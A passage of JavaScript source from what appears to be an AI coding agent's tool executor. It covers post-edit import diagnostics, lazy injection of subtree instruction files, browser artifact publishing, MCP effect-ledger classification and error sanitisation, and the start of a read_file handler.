    capTimer = setTimeout(() => resolve(null), EDIT_DIAGNOSTICS_WALL_MS);
    if (typeof capTimer.unref === "function") capTimer.unref();
  });
  try {
    return await Promise.race([query, cap]);
  } finally {
    clearTimeout(capTimer);
  }
}

/** Merge post-edit diagnostics into a successful edit result (no-op if none). */
export async function _withPostEditDiagnostics(
  result,
  filePath,
  cwd,
  additionalDirectories,
  managedCheckpoint = false,
  writtenContent = null,
  readFileLoopGuard = null,
) {
  // Parsing the bytes we just wrote is safe even when starting a language
  // server is forbidden. Feed definite local import mistakes back in the same
  // tool result; a successful write still means persistence, not test success.
  let enriched =
    result?.success === true && typeof writtenContent === "string"
      ? {
          ...result,
          validation: {
            persisted: true,
            testsExecuted: false,
            relativeImports: "not-checked",
            namedImports: "unverified",
            message:
              "File saved. This file operation did not run tests. relativeImports checks paths only. For explicit relative JS imports, verify any unchecked names against the module's exports. Static feedback does not establish test or task acceptance.",
          },
        }
      : result;
  if (
    result?.success === true &&
    typeof writtenContent === "string" &&
    /\.(?:js|mjs|cjs)$/i.test(filePath) &&
    process.env.CC_EDIT_DIAGNOSTICS !== "0"
  ) {
    try {
      const root = pickRootForFile(
        path.resolve(cwd || process.cwd(), filePath),
        workspaceRootsFor(cwd, additionalDirectories),
      );
      if (root) {
        const { collectFileImportDiagnostics } =
          await import("../lib/file-import-diagnostics.js");
        const checked = collectFileImportDiagnostics({
          filePath,
          content: writtenContent,
          workspaceRoot: root,
          namedExportEvidence: (target, stat) =>
            readFileLoopGuard?.namedExportEvidence?.(target, stat),
        });
        enriched = {
          ...enriched,
          validation: {
            ...enriched.validation,
            relativeImports: checked.status,
            namedImports: !checked.checkedNamedImports
              ? "unverified"
              : checked.uncheckedNamedImports || checked.truncated
                ? "partial"
                : "checked",
            checkedNamedImports: checked.checkedNamedImports,
            uncheckedNamedImports: checked.uncheckedNamedImports,
            checkedReferences: checked.checkedReferences,
            uncheckedReferences: checked.uncheckedReferences.length,
            truncated: checked.truncated,
            diagnosticsTruncated: checked.diagnostics.length > 8,
            ...(checked.reason ? { skipReason: checked.reason } : {}),
          },
        };
        if (checked.diagnostics.length) {
          enriched = {
            ...enriched,
            newDiagnostics: [
              ...(result.newDiagnostics || []),
              ...checked.diagnostics.slice(0, 8),
            ],
          };
        }
      }
    } catch {
      // Optional diagnostics must not turn a persisted edit into a failed one.
    }
  }
  // A cold language server is a long-lived child process. Starting one inside
  // a managed workspace transaction would keep a writer bound past tool
  // settlement and make commit/rollback unverifiable. Managed edits therefore
  // skip this best-effort enrichment; callers can request diagnostics after the
  // checkpoint has sealed.
  if (managedCheckpoint) return enriched;
  const newDiagnostics = await _postEditDiagnostics(
    filePath,
    cwd,
    additionalDirectories,
  );
  return newDiagnostics
    ? {
        ...enriched,
        newDiagnostics: [...(enriched.newDiagnostics || []), ...newDiagnostics],
      }
    : enriched;
}

// ─── Lazy subtree instruction injection (large-monorepo lever) ─────────────
//
// cc.md / CLAUDE.md / AGENTS.md that sit BELOW the startup cwd are intentionally
// NOT loaded up front — they cost tokens for subtrees a run may never touch.
// When a tool first ACCESSES a path inside such a subtree, we inject that
// subtree's directory instructions into the tool result (the SAME channel as
// newDiagnostics), exactly once per subtree per agent session. A stateful
// SubtreeInstructionLoader per root/session remembers what it already injected so a
// second access to the same subtree is a no-op. Disable with
// CC_SUBTREE_INSTRUCTIONS=0. Common case (no cc.md below cwd) → zero cost.
const _subtreeLoaderPool = new Map(); // root -> Map<session scope, loader>

async function _getSubtreeLoader(cwd, sessionScope = "__legacy__") {
  const root = path.resolve(cwd || process.cwd());
  let scopedLoaders = _subtreeLoaderPool.get(root);
  if (!scopedLoaders) {
    scopedLoaders = new Map();
    _subtreeLoaderPool.set(root, scopedLoaders);
  }
  let loader = scopedLoaders.get(sessionScope);
  if (!loader) {
    const { SubtreeInstructionLoader } =
      await import("../lib/project-instructions.js");
    let instructionExcludes;
    try {
      const { readStringArraySetting } =
        await import("../lib/settings-loader.cjs");
      instructionExcludes = readStringArraySetting("instructionExcludes", {
        cwd: root,
      });
    } catch {
      instructionExcludes = undefined; // fail-open — honor no excludes
    }
    loader = new SubtreeInstructionLoader({
      repoRoot: root,
      baseDir: root,
      instructionExcludes,
    });
    scopedLoaders.set(sessionScope, loader);
  }
  return loader;
}

/** Test/shutdown hook: forget every remembered subtree-injection set. */
export function _resetSubtreeInstructionLoaders() {
  _subtreeLoaderPool.clear();
}

/**
 * Freshly-discovered subtree instruction files for a path a tool just touched,
 * with their (capped) content read for inline injection — or null when the
 * subtree has no NEW cc.md/CLAUDE.md/AGENTS.md (the common case → zero cost).
 */
async function _prepareSubtreeInstructions(
  accessedPaths,
  cwd,
  sessionScope = "__legacy__",
) {
  if (process.env.CC_SUBTREE_INSTRUCTIONS === "0") return null;
  try {
    const loader = await _getSubtreeLoader(cwd, sessionScope);
    const discovered = new Map();
    for (const accessedPath of Array.isArray(accessedPaths)
      ? accessedPaths
      : [accessedPaths]) {
      for (const candidate of loader.discover(accessedPath)) {
        discovered.set(candidate.identity, candidate);
      }
    }
    const fresh = [...discovered.values()];
    if (!fresh || !fresh.length) return null;
    const { DEFAULT_MAX_FILE_BYTES } =
      await import("../lib/project-instructions.js");
    const out = [];
    const errors = [];
    for (const f of fresh) {
      try {
        const buf = fs.readFileSync(f.path);
        const truncated = buf.length > DEFAULT_MAX_FILE_BYTES;
        const content = (
          truncated ? buf.slice(0, DEFAULT_MAX_FILE_BYTES) : buf
        ).toString("utf-8");
        out.push({
          path: f.path,
          scope: f.scope || "project",
          content,
          ...(truncated ? { truncated: true } : {}),
        });
      } catch (err) {
        errors.push({ path: f.path, message: err.message });
      }
    }
    // Commit only after every candidate in the source/target batch has been
    // read. Any failure leaves the entire batch discoverable for a retry.
    if (!errors.length) loader.commit(fresh);
    return out.length || errors.length ? { instructions: out, errors } : null;
  } catch (err) {
    // Paths outside cwd are handled by the normal path/sandbox authority and
    // have no cwd-subtree rules. Other failures remain visible to mutation
    // preflight so they cannot silently widen authority.
    if (err?.code === "ERR_SUBTREE_INSTRUCTION_BOUNDARY") return null;
    return {
      instructions: [],
      errors: [{ path: null, message: err?.message || String(err) }],
    };
  }
}

async function _subtreeInstructionsFor(accessedPath, cwd, sessionScope) {
  const prepared = await _prepareSubtreeInstructions(
    accessedPath,
    cwd,
    sessionScope,
  );
  return prepared?.instructions?.length ? prepared.instructions : null;
}

async function _preflightMutationSubtreeInstructions(
  accessedPaths,
  cwd,
  sessionScope,
) {
  const prepared = await _prepareSubtreeInstructions(
    accessedPaths,
    cwd,
    sessionScope,
  );
  if (!prepared) return null;
  if (prepared.errors?.length) {
    return {
      error:
        "[Subtree Instructions] Mutation blocked because applicable instructions could not be loaded. No mutation was performed.",
      policy: { decision: "blocked", via: "subtree-instructions" },
      instructionLoadErrors: prepared.errors,
      mutationPerformed: false,
      ...(prepared.instructions?.length
        ? { subtreeInstructions: prepared.instructions }
        : {}),
    };
  }
  if (!prepared.instructions?.length) return null;
  return {
    error:
      "[Subtree Instructions] Mutation deferred before its first effect. Review these authoritative subtree rules, then retry the tool call.",
    policy: { decision: "deferred", via: "subtree-instructions" },
    subtreeInstructions: prepared.instructions,
    mutationPerformed: false,
  };
}

/**
 * Attach freshly-discovered subtree instructions to a SUCCESSFUL tool result
 * (no-op on an error result or when the subtree has nothing new).
 */
async function _withSubtreeInstructions(
  result,
  accessedPath,
  cwd,
  sessionScope,
) {
  if (result && result.error) return result;
  const subtreeInstructions = await _subtreeInstructionsFor(
    accessedPath,
    cwd,
    sessionScope,
  );
  return subtreeInstructions ? { ...result, subtreeInstructions } : result;
}

/**
 * Drop skills whose `paths:` frontmatter scopes them to a different subtree than
 * the agent's cwd (large-monorepo lazy skill surface). A skill with no `paths`
 * applies everywhere, so a skill set with none is returned unchanged. Best-effort:
 * any failure (or an unlocatable project root → relCwd "") falls open to the full
 * list, never hiding a skill spuriously.
 */
async function filterSkillsByCwd(skills, cwd) {
  try {
    if (!Array.isArray(skills) || skills.every((s) => !s?.paths)) return skills;
    const { filterSkillsByRelCwd, relCwdForCwd } =
      await import("../lib/skill-path-scope.js");
    const { findProjectRoot } = await import("../lib/project-detector.js");
    const root = (cwd && findProjectRoot(cwd)) || cwd || "";
    return filterSkillsByRelCwd(skills, relCwdForCwd(cwd, root));
  } catch {
    return skills; // fail-open: never hide a skill because scoping errored
  }
}

async function promoteBrowserGeneratedArtifact(
  filePath,
  { sessionId = null, title, kind, failureLabel } = {},
) {
  if (!filePath) return { artifact: null, error: null };
  try {
    const { ArtifactStore, publicArtifactMetadata } =
      await import("../lib/artifact-store.js");
    const entry = new ArtifactStore().publish({
      filePath,
      title,
      kind,
      sessionId: sessionId ? String(sessionId) : null,
    });
    return { artifact: publicArtifactMetadata(entry), error: null };
  } catch (err) {
    const code =
      typeof err?.code === "string"
        ? err.code.replace(/[^A-Z0-9_-]/gi, "").slice(0, 40)
        : "";
    return {
      artifact: null,
      error: `${failureLabel} artifact publication failed${code ? ` (${code})` : ""}`,
    };
  } finally {
    try {
      fs.rmSync(filePath, { force: true });
    } catch {
      /* best-effort cleanup */
    }
  }
}

async function promoteBrowserScreenshot(
  filePath,
  { sessionId = null, title = "Browser screenshot" } = {},
) {
  return promoteBrowserGeneratedArtifact(filePath, {
    sessionId,
    title,
    kind: "screenshot",
    failureLabel: "browser screenshot",
  });
}

async function promoteBrowserDownload(
  filePath,
  { sessionId = null, title = "Browser download" } = {},
) {
  return promoteBrowserGeneratedArtifact(filePath, {
    sessionId,
    title,
    kind: "data",
    failureLabel: "browser download",
  });
}

async function publishBrowserEvidence(envelope, sessionId) {
  if (!envelope?.envelopeDigest) return { artifact: null, error: null };
  try {
    const { ArtifactStore, publicArtifactMetadata } =
      await import("../lib/artifact-store.js");
    const {
      browserEvidenceDigest,
      canonicalBrowserEvidenceJson,
      verifyBrowserEvidenceEnvelope,
    } = await import("../lib/browser-evidence.js");
    verifyBrowserEvidenceEnvelope(envelope);
    if (!sessionId || String(sessionId) !== envelope.binding.session.id) {
      throw new Error("browser evidence is not bound to the active session");
    }
    const data = `${canonicalBrowserEvidenceJson(envelope)}\n`;
    const expectedFileDigest = browserEvidenceDigest(data).slice(
      "sha256:".length,
    );
    const expectedLineage = {
      schema: envelope.schema,
      sessionId: envelope.binding.session.id,
      sessionRevision: envelope.binding.session.revision,
      diffDigest: envelope.binding.diff.digest,
      testRunId: envelope.binding.testRun.id,
    };
    const store = new ArtifactStore();
    const published = store.publishDataOnce({
      data,
      fileName: "browser-evidence-envelope.json",
      title: `Browser evidence ${envelope.binding.session.id}@${envelope.binding.session.revision}`,
      kind: "data",
      mime: "application/json",
      sessionId: String(sessionId),
      immutable: true,
      recordDigest: envelope.envelopeDigest,
      lineage: expectedLineage,
    });
    const entry = published.entry;
    const integrity = store.verifyIntegrity(entry);
    if (
      !integrity.ok ||
      entry.sessionId !== String(sessionId) ||
      entry.immutable !== true ||
      entry.recordDigest !== envelope.envelopeDigest ||
      entry.sha256 !== expectedFileDigest ||
      canonicalBrowserEvidenceJson(entry.lineage) !==
        canonicalBrowserEvidenceJson(expectedLineage)
    ) {
      throw new Error("persisted evidence authority failed verification");
    }
    return {
      artifact: publicArtifactMetadata(entry),
      error: null,
    };
  } catch (error) {
    const code =
      typeof error?.code === "string"
        ? error.code.replace(/[^A-Z0-9_-]/giu, "").slice(0, 40)
        : "";
    return {
      artifact: null,
      error: `browser evidence artifact publication failed${code ? ` (${code})` : ""}`,
    };
  }
}

async function resolveBrowserUploadArtifact(artifactId, sessionId) {
  const { ArtifactStore, publicArtifactMetadata } =
    await import("../lib/artifact-store.js");
  const store = new ArtifactStore();
  return store.withIndexSnapshot((entries) => {
    const matches = entries.filter((entry) => entry.id === artifactId);
    if (matches.length !== 1) {
      throw new Error(
        matches.length === 0
          ? "upload artifact was not found"
          : "upload artifact authority is ambiguous",
      );
    }
    const entry = matches[0];
    if (!sessionId || entry.sessionId !== String(sessionId)) {
      throw new Error("upload artifact is not bound to the active session");
    }
    if (
      typeof entry.file !== "string" ||
      path.basename(entry.file) !== entry.file ||
      !(entry.file === entry.id || entry.file.startsWith(`${entry.id}.`)) ||
      !/^[a-f0-9]{64}$/u.test(String(entry.sha256 || ""))
    ) {
      throw new Error("upload artifact storage authority is invalid");
    }
    const integrity = store.verifyIntegrity(entry);
    if (!integrity.ok) {
      throw new Error("upload artifact failed digest verification");
    }
    const storedPath = store.storedPath(entry);
    if (fs.statSync(storedPath).size !== Number(entry.size)) {
      throw new Error("upload artifact size authority mismatch");
    }
    const temporaryDirectory = fs.mkdtempSync(
      path.join(os.tmpdir(), "cc-browser-upload-"),
    );
    const temporaryPath = path.join(
      temporaryDirectory,
      path.basename(entry.file || "upload.bin"),
    );
    try {
      fs.writeFileSync(temporaryPath, fs.readFileSync(storedPath), {
        flag: "wx",
        mode: 0o600,
        flush: true,
      });
    } catch (error) {
      fs.rmSync(temporaryDirectory, { recursive: true, force: true });
      throw error;
    }
    return {
      path: temporaryPath,
      metadata: publicArtifactMetadata(entry),
      cleanup: () =>
        fs.rmSync(temporaryDirectory, { recursive: true, force: true }),
    };
  });
}

const MCP_LEDGER_EFFECTS = new Set(["read", "unknown", "write", "destructive"]);

/**
 * Reduce descriptor + managed-host metadata to the host-owned contract written
 * to the MCP ledger. A server's read-only declaration is never promoted to a
 * read authorization. Server declarations may only make the classification
 * stricter (write/destructive) when host authority is absent.
 */
function mcpLedgerEffectContract(descriptor, hostPolicy) {
  const descriptorContract = descriptor?.effectContract || {};
  const hostContract = hostPolicy?.effectContract || {};
  const authorizedCandidate =
    hostContract.authorizedEffect || hostPolicy?.authorizedEffect;
  const authorizedEffect = MCP_LEDGER_EFFECTS.has(authorizedCandidate)
    ? authorizedCandidate
    : null;
  const declaredEffect = MCP_LEDGER_EFFECTS.has(
    descriptorContract.declaredEffect,
  )
    ? descriptorContract.declaredEffect
    : "unknown";
  // Host authority may raise an unknown/read declaration to a stricter effect,
  // but it may never downgrade the conservative peer risk floor. In
  // particular, an accidentally stale host `read` policy cannot turn a newly
  // declared write/destructive tool into a trusted read.
  const effect =
    declaredEffect === "destructive" || authorizedEffect === "destructive"
      ? "destructive"
      : declaredEffect === "write" || authorizedEffect === "write"
        ? "write"
        : declaredEffect === "unknown"
          ? "unknown"
          : authorizedEffect || "unknown";
  const annotations = descriptorContract.annotations || {};

  return {
    effect,
    destructive:
      effect === "destructive" || annotations.destructiveHint === true,
    sideEffecting: effect === "write" || effect === "destructive",
    idempotent:
      typeof annotations.idempotentHint === "boolean"
        ? annotations.idempotentHint
        : null,
    openWorld:
      typeof annotations.openWorldHint === "boolean"
        ? annotations.openWorldHint
        : null,
    trusted:
      authorizedEffect != null &&
      (hostContract.trusted === true || hostPolicy?.sourceTrusted === true) &&
      // Trust is valid only when the host authorization is at least as strict
      // as the merged effect. A stale host `read` classification cannot lend
      // trust to a server that now declares write/destructive behavior.
      authorizedEffect === effect &&
      // Trusted-read execution/parallelism requires the intersection promised
      // by the roadmap: a server read declaration plus host authorization.
      // An unmarked tool stays untrusted even when a host policy predicts read.
      (effect !== "read" || declaredEffect === "read"),
    source:
      hostContract.provenance ||
      descriptorContract.provenance ||
      descriptor?.source ||
      "mcp",
  };
}

function mcpLedgerScopes(args) {
  const resourceScopes = [];
  const networkScopes = [];
  const visit = (value, key = "", depth = 0) => {
    if (depth > 3 || value == null) return;
    if (Array.isArray(value)) {
      value.slice(0, 32).forEach((entry) => visit(entry, key, depth + 1));
      return;
    }
    if (typeof value === "object") {
      Object.entries(value)
        .slice(0, 64)
        .forEach(([childKey, childValue]) =>
          visit(childValue, childKey, depth + 1),
        );
      return;
    }
    if (typeof value !== "string") return;

    const normalizedKey = String(key).toLowerCase();
    const isNetworkScope = /url|uri|endpoint|origin|host/.test(normalizedKey);
    if (isNetworkScope) {
      networkScopes.push(value);
    }
    // URL/URI values can carry credentials, query secrets and private paths.
    // The network ledger normalizes them to origin only; never duplicate the
    // raw value into resourceScopes, whose identifiers are intentionally not
    // URL parsers. The input digest still binds the exact request at rest.
    if (
      !isNetworkScope &&
      /path|file|resource|repo|project|workspace/.test(normalizedKey)
    ) {
      resourceScopes.push(`${normalizedKey}:${value}`);
    }
  };
  visit(args || {});
  return { resourceScopes, networkScopes };
}

const MCP_TRANSPORT_OUTCOME_UNKNOWN_CODE = "CC_MCP_TRANSPORT_OUTCOME_UNKNOWN";
const MCP_PROTOCOL_RESULT_INVALID_CODE = "CC_MCP_PROTOCOL_RESULT_INVALID";
const MCP_RESULT_PROJECTION_FAILED_CODE = "CC_MCP_RESULT_PROJECTION_FAILED";

function safeMcpProperty(value, property) {
  if (!value || (typeof value !== "object" && typeof value !== "function")) {
    return undefined;
  }
  try {
    if (isProxy(value)) return undefined;
    const descriptor = Object.getOwnPropertyDescriptor(value, property);
    return descriptor && Object.hasOwn(descriptor, "value")
      ? descriptor.value
      : undefined;
  } catch {
    return undefined;
  }
}

function safeMcpErrorMessage(error) {
  if (safeMcpProperty(error, "mcpErrorCode") === "CC_MCP_RPC_ERROR") {
    const rpcCode = safeMcpProperty(error, "rpcCode");
    return Number.isSafeInteger(rpcCode)
      ? `MCP server returned a JSON-RPC error (code ${rpcCode})`
      : "MCP server returned a JSON-RPC error";
  }
  // HTTP status bodies are peer-controlled. The production transport omits
  // them at source, and this boundary independently prevents any MCP client
  // honoring the stable transport error code from projecting one into tool
  // results, models, or sessions.
  if (safeMcpProperty(error, "code") === "CC_MCP_HTTP_STATUS") {
    const status = safeMcpProperty(error, "status");
    return Number.isInteger(status) && status >= 100 && status <= 599
      ? `MCP HTTP request failed with status ${status}`
      : "MCP HTTP request failed";
  }
  const message = safeMcpProperty(error, "message");
  if (typeof message === "string" && message) return message;
  if (typeof error === "string" && error) return error;
  return "unknown error";
}

function safeMcpErrorCode(error, fallback) {
  const code = safeMcpProperty(error, "code");
  return typeof code === "string" && code ? code : fallback;
}

function projectMcpCallError(error) {
  const projected = new Error(safeMcpErrorMessage(error));
  const code = isMcpRpcError(error)
    ? "CC_MCP_RPC_ERROR"
    : safeMcpErrorCode(error, null);
  if (code) projected.code = code;
  return projected;
}

function invalidMcpProtocolResult(cause) {
  const error = new TypeError("MCP result could not be inspected safely", {
    cause,
  });
  error.code = MCP_PROTOCOL_RESULT_INVALID_CODE;
  return error;
}

function mcpTransportOutcomeIsUnsafe(effectContract) {
  return !(
    effectContract?.effect === McpEffect.READ &&
    effectContract?.trusted === true
  );
}

function mcpOutcomeUnknownPayload(
  ledger,
  ticket,
  { phase, reasonCode = MCP_OUTCOME_UNKNOWN_CODE } = {},
) {
  const stableReasonCode =
    typeof reasonCode === "string" && reasonCode
      ? reasonCode
      : MCP_OUTCOME_UNKNOWN_CODE;
  try {
    markMcpLedgerOutcomeUnknown(ledger, stableReasonCode);
  } catch {
    // The public result must remain deterministic even for a hostile ledger.
  }
  return {
    error:
      "MCP tool may have completed, but its outcome is unknown; do not retry automatically until durable recovery is adjudicated.",
    code: MCP_OUTCOME_UNKNOWN_CODE,
    status: "outcome_unknown",
    outcomeUnknown: true,
    retryable: false,
    mcpLedgerId: safeMcpProperty(ticket, "ledgerId") || null,
    mcpLedgerIncident: {
      phase: phase || "settled",
      code: stableReasonCode,
    },
  };
}

async function executeToolInner(
  name,
  args,
  {
    skillLoader,
    skillAllowlist = null,
    skillOutcomeIndex,
    skillVectorAuthority,
    skillDecisionRuntime,
    skillRuntimeAdmission,
    skillRuntimeAdmissionRequired = false,
    skillRetrievalRevocationReader,
    cwd,
    parentMessages,
    interaction,
    sessionId,
    turnId,
    toolCallId,
    workflowEffectId = null,
    workflowChildEffectId = null,
    workflowChildSequence = null,
    workflowEffectProtocol = null,
    planManager = null,
    permissionRules = null,
    permissionRulesProvider = null,
    effectiveAllowedToolNames = null,
    hostManagedToolPolicy,
    hostManagedToolPolicyAuthority = null,
    externalToolDescriptors,
    externalToolExecutors,
    extraToolDefinitions = null,
    mcpClient,
    mcpToolCatalog = null,
    mcpCatalogBinding = null,
    mcpHostClient = mcpClient,
    mcpCallLedger = null,
    mcpConflictScheduler = null,
    mcpDispatchAdmission = null,
    subtreeInstructionScope = "__legacy__",
    memoryDb = null,
    permanentMemory = null,
    subAgentContract = null,
    llmOptions,
    evolutionIngress = null,
    shellPolicyOverrides,
    classifyAllShell = false,
    approvalGate,
    shellConfirm,
    additionalDirectories,
    sandbox,
    ruleAllowed = false,
    settingsVerdict = null,
    shellDispatchPolicyAuthority = null,
    subAgentDepth = 0,
    subAgentBudget = null,
    sessionBudget = null,
    interactiveApproval = false,
    settingsHooks = null,
    signal = null,
    backgroundSubAgents = null,
    subAgentUsageSink = null,
    strictUsageTelemetry = false,
    onUsageBoundary = null,
    onUsageSettlement = null,
    onProviderReceipt = null,
    onToolCallBoundary = null,
    onToolCallSettlement = null,
    backgroundUsageFailureState = null,
    toolAdmission = null,
    hostResourceBudget = null,
    readFileCache = null,
    readFileAccess = null,
    candidateExportCheck = null,
    reviewSnapshotRead = null,
    readFilePageMaxChars = MAX_TOOL_RESULT_CHARS,
    readFileLoopGuard = null,
    unattendedActionPolicy = null,
    managedCheckpoint = false,
    fileMutationScope = null,
    hermeticExecution = false,
    browserEvidenceBinding = null,
    browserOriginGrants = null,
    browserExpectedGrantRevisions = null,
    browserReplaySourceEnvelope = null,
    browserReplayAllowSideEffects = false,
    browserReplayAllowCredentials = false,
    // Hook-envelope tracing: this run's trace id, threaded into child loops
    // (spawn_sub_agent / isolated run_skill) as their parent_id.
    hookTraceId = null,
    skillLifecycleMode = "active",
    nonBlockingShell = false,
  },
) {
  const localToolDescriptor =
    externalToolDescriptors && typeof externalToolDescriptors === "object"
      ? externalToolDescriptors[name] || null
      : null;
  const runtimeDescriptor =
    getRuntimeToolDescriptor(name) || localToolDescriptor;
  // Subagent skill capability INTERSECT: null = unrestricted; a list (possibly
  // empty) restricts which skills run_skill/list_skills expose in this loop.
  const _skillAllowlist = Array.isArray(skillAllowlist) ? skillAllowlist : null;
  const skillAllowed = (s) =>
    !_skillAllowlist ||
    _skillAllowlist.includes(s.id) ||
    _skillAllowlist.includes(s.dirName);
  const hostToolPolicies =
    hostManagedToolPolicy?.tools || hostManagedToolPolicy?.toolPolicies || null;
  const hostToolPolicy =
    hostToolPolicies && typeof hostToolPolicies === "object"
      ? hostToolPolicies[name]
      : null;
  const hostToolDefinition = Array.isArray(
    hostManagedToolPolicy?.toolDefinitions,
  )
    ? hostManagedToolPolicy.toolDefinitions.find(
        (tool) => tool?.function?.name === name,
      ) || null
    : null;
  const buildPayload = (descriptor) =>
    descriptor
      ? {
          name: descriptor.name,
          kind:
            descriptor.kind ||
            descriptor.category ||
            descriptor.telemetry?.category ||
            descriptor.source ||
            null,
          category:
            descriptor.category ??
            descriptor.telemetry?.category ??
            descriptor.kind ??
            null,
        }
      : null;
  const descriptorPayload = buildPayload(runtimeDescriptor);
  const attachDescriptor = (payload, overrideDescriptor = null) => {
    const descriptor = buildPayload(overrideDescriptor || runtimeDescriptor);
    return descriptor
      ? copyHostToolOutputIdentity(
          { ...payload, toolDescriptor: descriptor },
          payload,
        )
      : payload;
  };
  const localToolExecutor =
    externalToolExecutors && typeof externalToolExecutors === "object"
      ? externalToolExecutors[name] || null
      : null;
  switch (name) {
    case "read_file": {
      const filePath = path.resolve(cwd, args.path);
      if (
        args.encoding !== undefined &&
        !["utf8", "utf16le"].includes(args.encoding)
      )
        return attachDescriptor({
          code: "CC_TEXT_FILE_ENCODING",
          error: "Unsupported text encoding. Use utf8 or utf16le.",
        });
      const resultMaxChars = Math.min(
        MAX_TOOL_RESULT_CHARS,
        readFilePageMaxChars,
      );
      const measurePageBytes = resultMaxChars < MAX_TOOL_RESULT_CHARS;
      const pathChanged = {
        code: "CC_READ_FILE_PATH_CHANGED",
        error: "The file path changed during authorization. Retry the read.",
      };
      if (readFileAccess && filePath !== readFileAccess.path)
        return attachDescriptor(pathChanged);
      // A saved-test check uses exactly the same read admission. This
      // host-only request never projects file bytes into the transcript or
      // counts the check as a page delivered to the model.
      if (candidateExportCheck) {
        if (
          reviewSnapshotRead ||
          !readFileAccess ||
          path.resolve(await fs.promises.realpath(cwd), args.path) !==
            readFileAccess.canonicalPath ||
          candidateExportCheck.path !== args.path
        )
          return attachDescriptor(pathChanged);
        const { checkDeclaredExports } =
          await import("../lib/candidate-module-exports.js");
        return attachDescriptor({
          candidateExports: await checkDeclaredExports(
            cwd,
            args.path,
            candidateExportCheck.requested,
            signal,
          ),
        });
      }
      // A read-only review freezes the new side of the diff. Apply the usual
      // authorization above, but never substitute the live checkout or load
      // its subtree instructions when the reviewed object is unavailable.
      if (reviewSnapshotRead) {
        const entry = reviewSnapshotRead(filePath);
        if (!entry || (args.encoding && args.encoding !== "utf8")) {
          return attachDescriptor({
            code: "CC_REVIEW_SNAPSHOT_UNAVAILABLE",
            error: "Only UTF-8 files in this review snapshot are available.",
          });
        }
        if (args.fileVersion != null && args.fileVersion !== entry.fileVersion)
          return attachDescriptor(changedReadVersion());
        return attachDescriptor(
          buildReadFilePage(
            args.hashed === true ? annotateLines(entry.content) : entry.content,
            { ...args, encoding: "utf8" },
            {
              filePath,
              fileVersion: entry.fileVersion,
              maxChars: resultMaxChars,
              measureBytes: measurePageBytes,
            },
          ),
        );
      }
      let page;
      try {
        const readPageWithinBudget = async (readSignal) => {
          const missingPath = (error) => {
            if (["ENOENT", "ENOTDIR"].includes(error?.code)) return null;
            throw error;
          };
          const canonicalPath = await fs.promises
            .realpath(filePath)
            .catch(missingPath);
          throwIfAborted(readSignal);
          if (!canonicalPath) return { error: "File not found: " + filePath };
          if (readFileAccess && canonicalPath !== readFileAccess.canonicalPath)
            return pathChanged;
          const fileStat = await fs.promises
            .stat(canonicalPath)
            .catch(missingPath);
          throwIfAborted(readSignal);
          if (!fileStat) return { error: "File not found: " + filePath };
          if (fileStat.isDirectory()) {
            return {
              error: `Path is a directory, not a file: ${filePath}. Use list_dir to see its contents.`,
            };
          }
          if (!fileStat.isFile()) {
            return {
              code: "CC_READ_FILE_NOT_REGULAR",
              error:
                "Read requires a regular file. Pipes and device files are unsupported.",
            };
          }
          const fileVersion = textFileVersion(fileStat);
          if (
            args.fileVersion !== undefined &&
            args.fileVersion !== fileVersion
          ) {
            readFileLoopGuard?.consumeRecoveryRead(filePath, args);
            return changedReadVersion();
          }
          if (fileStat.size > MAX_READ_FILE_BYTES) {
            if (
              args.raw === true &&
              args.hashed !== true &&
              Number.isSafeInteger(args.offset) &&
              args.offset > 0 &&
              Number.isSafeInteger(args.limit) &&
              args.limit > 0 &&
              (args.column === undefined ||
                (Number.isSafeInteger(args.column) && args.column > 0))
            ) {
              return readLargeTextPage(
                canonicalPath,
                fileStat,
                readSignal,
                args,
                resultMaxChars,
                measurePageBytes,
                readFileCache ?? fileStat,
              );
            }
            return {
              code: "CC_READ_FILE_SIZE_LIMIT",
              error: `File exceeds the ${MAX_READ_FILE_BYTES}-byte whole-file read limit. Search for the section or request a raw page with offset and limit.`,
            };
          }
          const cacheKeyFor = (request, pageBudget) =>
            JSON.stringify([
              canonicalPath,
              args.encoding ?? "auto",
              request.offset ?? null,
              request.limit ?? null,
              request.column ?? null,
              args.hashed === true,
              args.raw === true,
              pageBudget ?? null,
            ]);
          const initialCached = readFileCache?.get(
            cacheKeyFor(
              args,
              resultMaxChars === MAX_TOOL_RESULT_CHARS ? null : resultMaxChars,
            ),
          );
          // Guarded reads can need a continuation or a bounded recovery page.
          // Prepare their source before the guard synchronously records coverage.
          const decoded =
            readFileLoopGuard || initialCached?.fileVersion !== fileVersion
              ? await readRegularFileForPages(
                  canonicalPath,
                  fileStat,
                  readSignal,
                  args.encoding,
                )
              : null;
          const content = decoded?.content;
          throwIfAborted(readSignal);
          _fileObservedMtimes.set(filePath, fileStat.mtimeMs);
          let rendered;
          let nbView;
          let outline;
          const render = () => {
            if (rendered !== undefined) return rendered;
            nbView =
              args.raw !== true && /\.ipynb$/i.test(filePath)
                ? renderNotebook(content)
                : null;
            rendered =
              nbView ||
              (args.hashed === true ? annotateLines(content) : content);
            // Excerpts are data, never subtree instructions. Keep the index
            // separate from read coverage so it cannot claim the file was read.
            outline =
              ((args.offset == null && args.limit == null) ||
                Number(args.limit) >= 2000) &&
              content.length > MAX_TOOL_RESULT_CHARS &&
              /\.(?:md|mdx|txt)$/i.test(filePath)
                ? buildReadFileOutline(content)
                : null;
            return rendered;
          };
          const readPage = (request, maxChars = MAX_TOOL_RESULT_CHARS) => {
            const pageBudget = Math.min(maxChars, resultMaxChars);
            const cacheKey = cacheKeyFor(
              request,
              pageBudget === MAX_TOOL_RESULT_CHARS ? null : pageBudget,
            );
            const cached = readFileCache?.get(cacheKey);
            if (cached?.fileVersion === fileVersion)
              return structuredClone(cached.page);
            render();
            const pageOutline = pageBudget >= 12000 ? outline : null;
            const page = buildReadFilePage(
              rendered,
              { ...request, encoding: decoded.encoding },
              {
                filePath,
                fileVersion,
                // An unbounded large-document request starts with an index and a
                // small preview. A task-specific search can then avoid a full scan.
                maxChars:
                  pageOutline && request.offset == null && request.limit == null
                    ? Math.min(pageBudget, 12000)
                    : pageBudget,
                outline: pageOutline,
                measureBytes: measurePageBytes,
              },
            );
            if (nbView) page.notebook = true;
            if (readFileCache && !page.error) {
              readFileCache.delete(cacheKey);
              readFileCache.set(cacheKey, {
                fileVersion,
                page: structuredClone(page),
              });
              while (readFileCache.size > 8)
                readFileCache.delete(readFileCache.keys().next().value);
            }
            return page;
          };
          return readFileLoopGuard
            ? readFileLoopGuard.read(
                { ...args, encoding: decoded.encoding },
                { filePath, fileVersion, toolCallId, device: fileStat.dev },
                readPage,
                (charOffset) => {
                  const prefix = render().slice(0, charOffset);
